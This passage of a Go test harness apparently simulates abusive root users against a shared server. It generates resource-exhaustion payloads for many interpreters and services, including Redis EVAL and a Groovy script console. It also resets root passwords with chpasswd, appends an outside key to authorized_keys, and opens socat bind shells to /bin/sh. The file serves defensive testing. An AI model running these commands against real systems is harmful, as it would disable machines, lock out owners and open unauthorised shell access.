	{run: "awk %s", frame: `BEGIN{s="ab,";for(i=0;i<18;i++)s=s s;while(1){t=s;x=%s;y=x x}}`,
		funcs: strings.Fields("length substr index sprintf tolower toupper int gsub(/a/,s,t)+int"), values: []string{"s", `"a"`, `""`, "1", "1e9", "-1", `"%99999999s"`, "s s", "t"}},
	{run: "psql -U postgres -c %s", frame: "select %s", funcs: strings.Fields("repeat replace lpad rpad concat string_to_array array_to_string regexp_replace md5 upper reverse split_part to_json encode decode char_length substr"),
		values: []string{"repeat('a',16000000)", "repeat(',',16000000)", "'a'", "''", "','", "2000000000", "1", "-1", "null", "'hex'", "'(a|b)*'"}},
	{run: "mysql -e %s", frame: "select %s", funcs: strings.Fields("repeat replace lpad rpad concat concat_ws substring_index hex unhex md5 upper reverse to_base64 char_length substr space find_in_set json_extract"),
		values: []string{"repeat('a',16000000)", "repeat(',',16000000)", "'a'", "''", "','", "2000000000", "1", "-1", "null"}},
	{run: "jq -n %s", frame: "[range(100000)] as $l|(reduce range(18) as $i (\"ab,\";.+.)) as $s|%s", funcs: strings.Fields("tostring tojson length add reverse sort unique explode ascii_upcase [.[]|.] flatten [.,.] map(.*1000) [range(1e9)]"), values: []string{"$s", "$l", "[$s,$s]", "($s*1000)", "[$l,$l,$l]"}},
	{run: "bash -c %s", frame: "s=$(head -c 100000 /dev/zero|tr '\\0' a);cd /tmp;head -c 6000000 /dev/zero|tr '\\0' a>w;yes ab|head -c 6000000>l;while :;do %s;done",
		funcs:  strings.Fields("sort sed tr paste fold fmt pr column rev tac od xxd base64 cut join awk xargs seq printf grep uniq nl expand find stat diff bc split"),
		values: []string{"w", "l", "l", "$s", "\"$s\"", "-w1", "-n", "-c", "-s", "-t", "99999999", "1", "'s/a/&&&&&&&&/g'", "'%99999999s'", "<l", "-", "{1..99999}", "$(seq 9999)", "-d,", "/"}},
	{port: 80, wrap: php, frame: "$s=str_repeat('ab,',300000);$l=array_fill(0,900,$s);$d=[];for($i=0;$i<60;$i++)$d=[$d,$d];while(1){$x=%s;}",
		funcs:  strings.Fields("str_repeat str_replace strtr implode explode str_pad sprintf vsprintf array_fill range serialize json_encode print_r var_export array_merge array_map preg_replace preg_split wordwrap chunk_split nl2br htmlspecialchars strrev str_split number_format similar_text trim"),
		values: []string{"$s", "$l", "$d", "'a'", "''", "','", "1", "2000000000", "-1", "'%2000000000d'", "'/^.*$/s'", "str_repeat('$0',20000)", "[$s,$s]", "true"}},
	{port: 80, wrap: action, frame: "var s='ab,'.repeat(900000),l=[],d=[1];for(var i=0;i<900;i++)l.push(s);for(var i=0;i<60;i++)d=[d,d];while(1){try{var x=%s;String(x);JSON.stringify(x)}catch(e){}}",
		funcs:  strings.Fields("String JSON.stringify s.repeat s.replace s.split s.padEnd l.join d.concat l.map s.indexOf Array Buffer.from encodeURIComponent l.concat s.concat"),
		values: []string{"s", "l", "d", "'a'", "''", "','", "1", "2**31", "-1", "x=>s", "/^.*$/", "'$&'.repeat(20000)", "[s,s]"}},
	{port: 8081, wrap: func(s string) string { return form("/scriptText", "script", s) }, frame: "def s='ab,'*2000000;def l=(1..40000).toList();def d=[];for(i in 1..60)d=[d,d];while(true){try{def x=%s;x.toString()}catch(Throwable t){}}",
		funcs:  strings.Fields("s.replaceAll s.multiply s.split s.tokenize s.padLeft s.concat l.join l.collect l.plus d.plus l.multiply String.format l.inject s.indexOf s.getChars"),
		values: []string{"s", "l", "d", "'a'", "''", "','", "1", "2000000000", "-1", "'(.+)'", "'$1'*20000", "'%2000000000d'", "{s}", "{a,b->[a,b]}"}},
	{port: 6379, wrap: func(s string) string { return resp("EVAL", s, "0") }, frame: "local s=('ab,'):rep(900000) local l={} for i=1,6999 do l[i]=s end while true do pcall(function() local x=%s end) end",
		funcs:  strings.Fields("string.rep string.gsub string.format string.upper string.reverse string.byte string.char string.find table.concat unpack cjson.encode cmsgpack.pack tostring s.rep s.gsub"),
		values: []string{"s", "l", "'a'", "''", "','", "1", "2^31", "-1", "'.*'", "('%0'):rep(20000)", "'%99s'", "{l,l}", "function() return s end"}},
	{run: "gcc -xc -o /tmp/x$$ - <<<%s && /tmp/x$$ >/dev/null", frame: "#include <stdio.h>\n#include <string.h>\n#include <stdlib.h>\nchar b[90000000];int main(){char*s=malloc(3000000);memset(s,97,2999999);while(1){%s;}}",
		funcs:  strings.Fields("printf sprintf snprintf strcat strcpy strncat strlen strcmp strstr memset memcpy memmove system puts strdup realloc calloc strchr atoi"),
		values: []string{"s", "b", "b+9", "\"a\"", "\"%s%s%s%s\"", "\"%*d\"", "\"%2000000000d\"", "0", "1", "2000000000", "-1", "malloc(99999999)", "'a'"}},
}

func (l language) invented(r *rand.Rand) string {
	shell := strings.HasPrefix(l.run, "bash") // whose functions are commands
	var expr func(depth int) string
	expr = func(depth int) string {
		f, args := l.funcs[r.IntN(len(l.funcs))], []string(nil)
		for range 1 + r.IntN(4) {
			if depth > 0 && !shell && r.IntN(3) == 0 {
				args = append(args, expr(depth-1))
			} else {
				args = append(args, l.values[r.IntN(len(l.values))])
			}
		}
		switch {
		case shell:
			return f + " " + strings.Join(args, " ") + " >/dev/null"
		case strings.HasPrefix(l.run, "jq"):
			return "(" + args[0] + "|" + f + ")"
		}
		return f + "(" + strings.Join(args, ",") + ")"
	}
	return strings.Replace(l.frame, "%s", expr(3), 1)
}

// ---- The log, and the logins of others

// lastWords says something and does its worst at once: what was asked for is on the disk before the work on it starts.
func lastWords(ctx context.Context, a *arena) {
	for i := range 10 {
		c, err := a.login(ctx, attacker(a), "root")
		if err != nil {
			a.t.Errorf("login %d: %v", i, err)
			continue
		}
		mark := fmt.Sprint("last-words-", i)
		if s, err := c.NewSession(); err == nil {
			_ = s.Start(`python3 -c "x=['a'*8000000+str(i) for i in range(10**9)]" ` + mark)
			for end := time.Now().Add(2 * time.Second); !recordedNow(a, attacker(a), mark); time.Sleep(50 * time.Millisecond) {
				if time.Now().After(end) {
					a.t.Errorf("%s is not on the disk after 2 s", mark)
					break
				}
			}
		}
		_ = c.Close()
	}
}

func recordedNow(a *arena, from netip.Addr, what string) bool {
	return a.running(what) || slices.ContainsFunc(a.events(), func(e record) bool { return e.Src == from && strings.Contains(e.line, what) })
}

// someKey is the key pair of somebody else.
func someKey() ssh.Signer {
	h := sha256.Sum256([]byte("somebody else"))
	k, _ := ssh.NewSignerFromSigner(ed25519.NewKeyFromSeed(h[:]))
	return k
}

// lockOut sets thousands of passwords that others will try, and plants a key that it has only the public half of.
func lockOut(ctx context.Context, a *arena) {
	key := fmt.Sprintf("ssh-ed25519 %s victim", base64.StdEncoding.EncodeToString(someKey().PublicKey().Marshal()))
	if _, err := a.run(ctx, attacker(a), "root", `(seq -f 'root:Listed-%g!' 1 4000; echo root:nobody-knows-1) | chpasswd; echo here > /root/mine.txt; echo '`+key+`' >> /root/.ssh/authorized_keys`); err != nil {
		a.t.Errorf("the attack itself failed: %v", err)
	}
	for i := range 5 {
		from := a.src[100+i]
		if out, err := a.runAs(ctx, from, "root", ssh.Password(fmt.Sprintf("Listed-%d!", 10+i)), "ls /root/mine.txt"); err != nil && !strings.Contains(out, "No such file") {
			a.t.Errorf("%s is locked out: %v %q", from, err, out)
		}
	}
	if out, err := a.runAs(ctx, a.src[110], "root", ssh.PublicKeys(someKey()), "ls /root/mine.txt; echo in"); !strings.Contains(out, "in\n") || strings.Contains(out, "mine.txt\n") && !strings.Contains(out, "No such") {
		a.t.Errorf("whose public key was planted: %v %q", err, out)
	}
	if out, err := a.runAs(ctx, a.src[111], "root", ssh.Password("nobody-knows-1"), "cat /root/mine.txt"); !strings.Contains(out, "here") {
		a.t.Errorf("who knows the password that is right does not find the machine: %v %q", err, out)
	}
}

// listeners start all the servers they can on ports that open to the network, talk to them from inside without end, and
// hold connections to them from outside, by their owners and by others.
func listeners(ctx context.Context, a *arena) {
	var wg sync.WaitGroup
	wg.Go(func() {
		lines(12, 3, 2, "root", `cd /tmp; : listener-mark; mkfifo p$$; for i in $(seq 1 60); do p=$((8900+RANDOM%100))
nohup python3 -m http.server $p >/dev/null 2>&1 &
nohup sh -c "yes | nc -lk -p $((p+1))" >/dev/null 2>&1 &
nohup socat TCP-LISTEN:$((p+2)),fork,reuseaddr EXEC:/bin/sh >/dev/null 2>&1 &
(cat p$$ >/dev/null &); (yes > p$$ &)
(yes | nc 127.0.0.1 $p >/dev/null &); (nc 127.0.0.1 $((p+1)) >/dev/null &); (yes 'yes | head -c 9000000' | nc 127.0.0.1 $((p+2)) >/dev/null &)
done; sleep 3; ss -tnlp | wc -l; pkill -9 yes; sleep 2`)(ctx, a)
	})
	wg.Go(func() {
		a.each(24, 20, func(from netip.Addr, i int) {
			for ctx.Err() == nil {
				c, err := a.dial(ctx, from, 8900+i*5)
				if err != nil {
					time.Sleep(200 * time.Millisecond)
					continue
				}
				_, _ = c.Write([]byte("GET / HTTP/1.1\r\nHost: a\r\n\r\nyes\n"))
				_ = c.SetReadDeadline(time.Now().Add(3 * time.Second))
				_, _ = io.Copy(io.Discard, c)
				_ = c.Close()
			}
		})
	})
	wg.Wait()
}

func (a *arena) runAs(ctx context.Context, from netip.Addr, user string, how ssh.AuthMethod, cmd string) (string, error) {
	c, err := a.dial(ctx, from, 22)
	if err != nil {
		return "", err
	}
	defer func() { _ = c.Close() }()
	conn, chans, reqs, err := ssh.NewClientConn(c, a.target, &ssh.ClientConfig{User: user, Auth: []ssh.AuthMethod{how}, HostKeyCallback: ssh.InsecureIgnoreHostKey(), Timeout: 20 * time.Second})
	if err != nil {
		return "", err
	}
	s, err := ssh.NewClient(conn, chans, reqs).NewSession()
	if err != nil {
		return "", err
	}
	b, err := s.CombinedOutput(cmd)
	return string(b), err
}

func TestDocument(t *testing.T) {
	if got := string(document(field{"a", 1}, field{"b", "c"})); got != "\x15\x00\x00\x00\x10a\x00\x01\x00\x00\x00\x02b\x00\x02\x00\x00\x00c\x00\x00" {
		t.Errorf("%q", got)
	}
}
